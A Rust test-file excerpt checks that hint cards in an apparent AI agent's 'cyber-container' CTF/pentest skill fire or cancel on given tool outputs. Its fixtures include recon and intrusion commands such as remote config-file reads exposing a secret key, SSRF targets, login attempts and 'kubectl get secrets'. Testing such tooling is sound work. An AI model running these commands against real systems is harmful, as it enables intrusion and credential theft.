        coord.observe_context(ctx);
        assert!(
            fires(&mut coord, cmd, "HTTP/1.1 200 OK\n"),
            "must fire for internal relay `{cmd}`"
        );
    }

    // 2. Appendix-specific `cancel_on_args_regex` on domain triage cards: loading an UNRELATED
    //    appendix must NOT cancel another active domain triage card, while loading its own DOES.
    let crypto_spec = load_single("crypto-math-triage.yaml");
    let pwn_spec = load_single("pwn-elf-abi-triage.yaml");
    let mut coord = RecencyImprintCoordinator::new(
        compile_skill_imprints("cyber-container", &[crypto_spec, pwn_spec]),
        ImprintCoordinatorConfig::default(),
    );
    coord.on_worker_cold_start();
    // Pure RE `file` output + RSA public key unlock both cards mid-session.
    exec(
        &mut coord,
        "bash_pty",
        &json!({"command": "file ./chall && cat pub.pem"}),
        "chall: ELF 64-bit LSB executable, x86-64, stripped\n-----BEGIN PUBLIC KEY-----\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1);
    assert_eq!(coord.rule_states()[1].remaining_turns, 1);

    // Loading `reverse-pwn-elf` cancels ONLY pwn_elf_abi_triage, leaving crypto_math_triage active!
    exec(
        &mut coord,
        "skill_load",
        &json!({"name": "cyber-container", "section": "appendix", "appendix_name": "reverse-pwn-elf"}),
        "# Reverse/Pwn\n",
    );
    assert_eq!(coord.rule_states()[0].remaining_turns, 1, "crypto card must survive unrelated skill_load");
    assert_eq!(coord.rule_states()[1].remaining_turns, 0, "pwn card must cancel on reverse-pwn-elf");

    // 3. `web-parser-quirks.yaml` now routes to `web-protocol-logic`.
    let wpq = load_single("web-parser-quirks.yaml");
    assert!(wpq.body.contains("appendix_name=\"web-protocol-logic\""));
}

#[test]
fn audited_imprint_deadlocks_and_output_mismatches_are_resolved() {
    // 1. `fastcgi-port9000.yaml`: verb-before-9000 + curl exit 52/56 now fire cleanly.
    let mut fcgi = coord_for("fastcgi-port9000.yaml");
    fcgi.observe_context("Server: nginx/1.24 + index.php");
    let mut meta52 = BTreeMap::new();
    meta52.insert("exit_code".to_owned(), json!(52));
    fcgi.on_tool_executed(ImprintToolOutcome {
        tool_name: "bash_pty",
        arguments: &json!({"command": "curl -sS -i http://127.0.0.1:9000/"}),
        output_content: "curl: (52) Empty reply from server\n",
        output_metadata: &meta52,
        offloaded_path: None,
        is_error: true,
        ledger_delta: false,
    });
    assert_eq!(fcgi.render_for_turn(false, None).len(), 1);

    // 2. `kb-zero-hit-expand.yaml`: companion card fires on non-empty `kb-search: 0 hits` output.
    let kb_path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../skills/cyber-container/imprints/kb-zero-hit-expand.yaml");
    let kb_parsed: ImprintFile =
        yaml_serde::from_str(&std::fs::read_to_string(&kb_path).unwrap()).unwrap();
    assert_eq!(kb_parsed.imprints.len(), 4);
    assert!(
        kb_parsed
            .imprints
            .iter()
            .any(|r| r.id == "container_local_kb_before_web_search")
    );
    let mut kb_coord = RecencyImprintCoordinator::new(
        compile_skill_imprints("cyber-container", &kb_parsed.imprints),
        ImprintCoordinatorConfig::default(),
    );
    assert!(fires(
        &mut kb_coord,
        "kb-search obscureapp --limit 8",
        "kb-search: 0 hits for ['obscureapp']\n"
    ));

    // 3. `ctf-wordlist-craft.yaml`: matches `Permission denied (password).` AND pure Chinese auth failure.
    let mut wl_ssh = coord_for("ctf-wordlist-craft.yaml");
    assert!(fires(
        &mut wl_ssh,
        "ssh ops@10.0.0.9",
        "ops@10.0.0.9: Permission denied (password).\n"
    ));
    let mut wl_zh = coord_for("ctf-wordlist-craft.yaml");
    assert!(fires(
        &mut wl_zh,
        "curl -s -X POST http://10.0.0.9/login -d 'u=admin&p=123'",
        "{\"msg\":\"用户名或密码错误\"}\n"
    ));

    // 4. `forensics-recovery-triage.yaml`: unlocks on `.pcap` and `.zip`.
    let mut foren = coord_for("forensics-recovery-triage.yaml");
    foren.on_worker_cold_start();
    assert!(fires(&mut foren, "ls -la", "capture.pcapng\narchive.zip\n"));

    // 5. `deep-research/imprints/challenge-or-empty-pivot.yaml`: matches real `web_fetch` / `browser_research` strings.
    let dr_path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../skills/deep-research/imprints/challenge-or-empty-pivot.yaml");
    let dr_parsed: ImprintFile =
        yaml_serde::from_str(&std::fs::read_to_string(&dr_path).unwrap()).unwrap();
    for (tool, out) in [
        ("web_fetch", "local fetch received HTTP 403 from https://example.com"),
        ("browser_research", "browser extension is offline or unpaired: reconnect"),
    ] {
        let mut dr_coord = RecencyImprintCoordinator::new(
            compile_skill_imprints("deep-research", &dr_parsed.imprints),
            ImprintCoordinatorConfig::default(),
        );
        exec(&mut dr_coord, tool, &json!({}), out);
        assert_eq!(dr_coord.render_for_turn(false, None).len(), 1, "must fire for {tool}");
    }
}

#[test]
fn widened_imprint_blind_spots_fire_and_preserve_hygiene() {
    // 1. `file-read-source-audit.yaml`: POST JSON file read without `../` + REST `/download/`
    //    path read fire, while local `cat` stays silent.
    for (command, output) in [
        (
            r#"curl -s -X POST http://10.0.0.5/api/read -d '{"file":"/app/config.py"}'"#,
            "from flask import Flask\nSECRET_KEY = 'dev-secret'\n",
        ),
        (
            "curl -s http://10.0.0.5/download/app.py",
            "@app.route('/upload', methods=['POST'])\ndef upload(): pass\n",
        ),
    ] {
        let mut coord = coord_for("file-read-source-audit.yaml");
        assert!(
            fires(&mut coord, command, output),
            "must fire for widened remote file read `{command}`"
        );
    }
    let mut local_cat = coord_for("file-read-source-audit.yaml");
    assert!(!fires(
        &mut local_cat,
        "cat /app/main.py",
        "from fastapi import FastAPI\n@app.route('/health')\n"
    ));

    // 2. `kb-zero-hit-expand.yaml`: both zero-hit cards expose `web_search` alongside `web_fetch`.
    let kb_path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../skills/cyber-container/imprints/kb-zero-hit-expand.yaml");
    let kb_parsed: ImprintFile =
        yaml_serde::from_str(&std::fs::read_to_string(&kb_path).unwrap()).unwrap();
    assert_eq!(kb_parsed.imprints.len(), 4);
    for card in &kb_parsed.imprints[..2] {
        assert!(card.body.contains("web_search"), "{} must mention web_search", card.id);
        assert!(card.body.contains("web_fetch"), "{} must mention web_fetch", card.id);
    }

    // 3. `pivot-and-bridge-hypotheses.yaml`: unlocks on general Web/upload/403 zero-variance
    //    loops (not only SSRF/JS-sandbox), while staying silent on unrelated non-web context.
    let mut pivot_web = coord_for("pivot-and-bridge-hypotheses.yaml");
    pivot_web.observe_context("HTTP/1.1 403 Forbidden\nmultipart/form-data upload rejected");
    pivot_web.on_zero_variance_streak(3);
    let web_cards = pivot_web.render_for_turn(false, None);
    assert_eq!(web_cards.len(), 1, "must fire on Web/upload zero-variance streak");
    assert!(web_cards[0].contains("web_search"));

    let mut pivot_math = coord_for("pivot-and-bridge-hypotheses.yaml");
    pivot_math.observe_context("Factoring 1024-bit semiprime modulus N with e=65537");
    pivot_math.on_zero_variance_streak(3);
    assert!(
        pivot_math.render_for_turn(false, None).is_empty(),
        "must stay silent on unrelated crypto/math context"
    );

    // 4. `web-parser-quirks.yaml`: unlocks on modern HTTP/2 / uvicorn contexts and mentions non-PHP stacks.
    let mut wpq = coord_for("web-parser-quirks.yaml");
    wpq.observe_context("HTTP/2 422\nServer: uvicorn\n");
    wpq.on_zero_variance_streak(2);
    let wpq_cards = wpq.render_for_turn(false, None);
    assert_eq!(wpq_cards.len(), 1);
    assert!(wpq_cards[0].contains("Non-PHP"));
    assert!(wpq_cards[0].contains("web_search"));

    // 5. `stack-inventory-lookup.yaml`: fires on Vite `/assets/index-*.js` with uvicorn/vite context
    //    and cancels on `web_search` or `grype db search`.
    let mut stack = coord_for("stack-inventory-lookup.yaml");
    stack.observe_context("Server: uvicorn\nVite bundle detected");
    let mut meta0 = BTreeMap::new();
    meta0.insert("exit_code".to_owned(), json!(0));
    stack.on_tool_executed(ImprintToolOutcome {
        tool_name: "bash_pty",
        arguments: &json!({"command": "curl -s http://10.0.0.5/assets/index-9a8b7c.js"}),
        output_content: "console.log('app');\n",
        output_metadata: &meta0,
        offloaded_path: None,
        is_error: false,
        ledger_delta: false,
    });
    assert_eq!(stack.render_for_turn(false, None).len(), 1);

    // 6. `wordpress-cms-triage.yaml`: fires on X-Pingback xmlrpc.php and admin-ajax.php.
    for out in [
        "HTTP/1.1 200 OK\nX-Pingback: http://10.0.0.5/xmlrpc.php\n",
        "POST /wp-admin/admin-ajax.php HTTP/1.1\n",
    ] {
        let mut wp = coord_for("wordpress-cms-triage.yaml");
        assert!(fires(&mut wp, "curl -sS -i http://10.0.0.5/", out));
    }

    // 7. Inline `cyber-container/SKILL.md` cold-start imprints unlock mid-session on widened markers.
    let skill_path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../skills/cyber-container/SKILL.md");
    let raw = std::fs::read_to_string(&skill_path).expect("read cyber-container SKILL.md");
    let (fm, _) = crate::m02_progressive_skills::parse_skill_md(&raw).expect("parse SKILL.md");
    let compiled = compile_skill_imprints("cyber-container", &fm.imprints);

    for (expected_id, marker) in [
        ("container_session_cookie_jwt", "Authorization: Bearer abcdef1234567890"),
        ("container_session_cookie_jwt", "Set-Cookie: __Secure-auth=xyz; HttpOnly"),
        ("container_sqli_auth_tooling", "Fatal error: Uncaught PDOException: SQLSTATE"),
        ("container_ssrf_tooling", "{\"target_url\": \"http://127.0.0.1:8080/internal\"}"),
        ("container_yaml_cloud_audit", "Found terraform.tfstate and docker.sock"),
    ] {
        let mut c = RecencyImprintCoordinator::new(compiled.clone(), ImprintCoordinatorConfig::default());
        c.on_worker_cold_start();
        // Flush unconditional cold_start_hygiene turn 0.
        let _ = c.render_for_turn(false, None);
        c.observe_context(marker);
        let active: Vec<String> = c
            .rule_states()
            .into_iter()
            .filter(|s| s.remaining_turns > 0)
            .map(|s| s.id)
            .collect();
        assert!(
            active.iter().any(|id| id == expected_id),
            "expected `{expected_id}` to unlock on `{marker}`, got {active:?}"
        );
    }
}

#[test]
fn overnight_new_imprints_fire_suppress_and_avoid_false_positives() {
    // 1. `cloud-k8s-iam-triage.yaml`
    let cloud_spec = load_single("cloud-k8s-iam-triage.yaml");
    assert_eq!(cloud_spec.id, "container_cloud_k8s_iam_triage");
    for (cmd, out) in [
        ("curl -sS -i http://10.0.0.5:8200/v1/sys/health", "HTTP/1.1 200 OK\nX-Vault-Request: true\n"),
        ("env", "ETCDCTL_ENDPOINTS=http://etcd:2379\n"),
        ("curl -s http://10.0.0.5:5000/v2/_catalog", "GET /v2/_catalog -> {\"repositories\":[\"app\"]}\n"),
        ("kubectl get secrets", "sh.helm.release.v1.prod.v1   helm.sh/release.v1\n"),
        (
            "kubectl auth can-i --list",
            "Resources   Non-Resource URLs   Resource Names   Verbs\nsecrets     []                  []               [get list]\n",
        ),
        ("cat role.yaml", "apiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRole\n"),
    ] {
        let mut coord = coord_for("cloud-k8s-iam-triage.yaml");
        exec(&mut coord, "bash_pty", &json!({"command": cmd}), out);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "cloud imprint must fire on `{cmd}`");
        assert!(cards[0].contains("iam-audit"));
        assert!(cards[0].contains("asset_write"));
    }
    for (cmd, out) in [
        ("curl -s http://10.0.0.5/health", "{\"status\":\"ok\"}\n"),
        ("ls -la", "total 12\n-rw-r--r-- 1 root root 100 app.py\n"),
    ] {
        let mut coord = coord_for("cloud-k8s-iam-triage.yaml");
        assert!(!fires(&mut coord, cmd, out), "cloud imprint must stay silent on `{cmd}`");
    }
    let mut cloud_cancel = coord_for("cloud-k8s-iam-triage.yaml");
    exec(&mut cloud_cancel, "bash_pty", &json!({"command": "env"}), "VAULT_ADDR=http://vault:8200\n");
    assert_eq!(cloud_cancel.rule_states()[0].remaining_turns, 1);
    exec(
        &mut cloud_cancel,
        "bash_pty",
        &json!({"command": "iam-audit rbac.txt --paths --json"}),
        "{\"findings\":[]}\n",
    );
    assert_eq!(cloud_cancel.rule_states()[0].remaining_turns, 0);

    // 2. `pwn-heap-fsop-seccomp.yaml`
    let pwn_spec = load_single("pwn-heap-fsop-seccomp.yaml");
    assert_eq!(pwn_spec.id, "container_pwn_heap_fsop_seccomp");
    for (cmd, out) in [
        ("./chall < payload", "double free or corruption (fasttop)\nAborted\n"),
        ("./chall < payload", "free(): invalid next size (fast)\n"),
        ("./chall < payload", "Bad system call (core dumped)\n"),
        ("gdb -batch -ex 'x/4gx buf' ./chall", "0x7ffff7e1a6a0 <_IO_wfile_jumps>\n"),
    ] {
        let mut coord = coord_for("pwn-heap-fsop-seccomp.yaml");
        exec(&mut coord, "bash_pty", &json!({"command": cmd}), out);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "pwn heap/fsop/seccomp imprint must fire on `{out}`");
        assert!(cards[0].contains("pwn-init"));
        assert!(cards[0].contains("sanitized-test"));
    }
    for (cmd, out) in [
        ("file ./chall", "chall: ELF 64-bit LSB pie executable, x86-64\n"),
        ("./chall", "Segmentation fault (core dumped)\n"),
    ] {
        let mut coord = coord_for("pwn-heap-fsop-seccomp.yaml");
        assert!(!fires(&mut coord, cmd, out), "pwn heap imprint must stay silent on `{cmd}`");
    }
    let mut pwn_cancel = coord_for("pwn-heap-fsop-seccomp.yaml");
    exec(&mut pwn_cancel, "bash_pty", &json!({"command": "./chall"}), "SIGSYS\n");
    assert_eq!(pwn_cancel.rule_states()[0].remaining_turns, 1);
    exec(
        &mut pwn_cancel,
        "bash_pty",
        &json!({"command": "pwn-init ./chall --seccomp"}),
        "{\"arch\":\"x86_64\"}\n",
    );
    assert_eq!(pwn_cancel.rule_states()[0].remaining_turns, 0);

    // 3. `http-filter-boundary-triage.yaml`
    let waf_spec = load_single("http-filter-boundary-triage.yaml");
    assert_eq!(waf_spec.id, "container_http_filter_boundary_triage");
    for (cmd, out) in [
        (
            "curl -sS -i http://10.0.0.5/search?q=1",
            "HTTP/1.1 403 Forbidden\nServer: openresty\n\nRequest Rejected\n",
        ),
        (
            "curl -sS -i http://10.0.0.5/api",
            "HTTP/1.1 406 Not Acceptable\nX-WAF: ModSecurity\n",
        ),
        ("curl -s http://10.0.0.5/api", "Blocked by WAF security policy\n"),
    ] {
        let mut coord = coord_for("http-filter-boundary-triage.yaml");
        exec(&mut coord, "bash_pty", &json!({"command": cmd}), out);
        let cards = coord.render_for_turn(false, None);
        assert_eq!(cards.len(), 1, "http filter imprint must fire on `{out}`");
        assert!(cards[0].contains("http-diff"));
        assert!(cards[0].contains("spa-recon"));
    }
    for (cmd, out) in [
        (
            "curl -sS -i http://10.0.0.5/admin",
            "HTTP/1.1 403 Forbidden\nContent-Type: application/json\n\n{\"error\":\"forbidden\"}\n",
        ),
        ("curl -sS -i http://10.0.0.5/missing", "HTTP/1.1 404 Not Found\n"),
    ] {
        let mut coord = coord_for("http-filter-boundary-triage.yaml");
        assert!(!fires(&mut coord, cmd, out), "http filter imprint must stay silent on `{out}`");
    }
    let mut waf_cancel = coord_for("http-filter-boundary-triage.yaml");
    exec(
        &mut waf_cancel,
        "bash_pty",
        &json!({"command": "curl -sS -i http://10.0.0.5/"}),
        "HTTP/1.1 403 Forbidden\nX-WAF: block\n",
    );
    assert_eq!(waf_cancel.rule_states()[0].remaining_turns, 1);
    exec(
        &mut waf_cancel,
        "bash_pty",
        &json!({"command": "http-diff http://10.0.0.5/ -p 'head|METHOD=HEAD'"}),
        "baseline 403\n",
    );
    assert_eq!(waf_cancel.rule_states()[0].remaining_turns, 0);

    // 4. `js-ssr-bundle-and-serialization-triage.yaml` recommends and cancels on `spa-recon`.
    let mut js_coord = coord_for("js-ssr-bundle-and-serialization-triage.yaml");
    exec(
        &mut js_coord,
        "bash_pty",
        &json!({"command": "curl -s http://10.0.0.5/"}),
        "<script id=\"__NEXT_DATA__\" type=\"application/json\">{}</script>\n",
    );
    let js_cards = js_coord.render_for_turn(false, None);
    assert_eq!(js_cards.len(), 1);
    assert!(js_cards[0].contains("spa-recon"));
    let mut js_cancel = coord_for("js-ssr-bundle-and-serialization-triage.yaml");
    exec(
        &mut js_cancel,
        "bash_pty",
        &json!({"command": "curl -s http://10.0.0.5/"}),
        "<script id=\"__NEXT_DATA__\" type=\"application/json\">{}</script>\n",
    );
    assert_eq!(js_cancel.rule_states()[0].remaining_turns, 1);
    exec(
        &mut js_cancel,
        "bash_pty",
        &json!({"command": "spa-recon http://10.0.0.5/ --fetch -k"}),
        "{\"routes\":[\"/api/v1/admin\"]}\n",
    );
    assert_eq!(js_cancel.rule_states()[0].remaining_turns, 0);
}
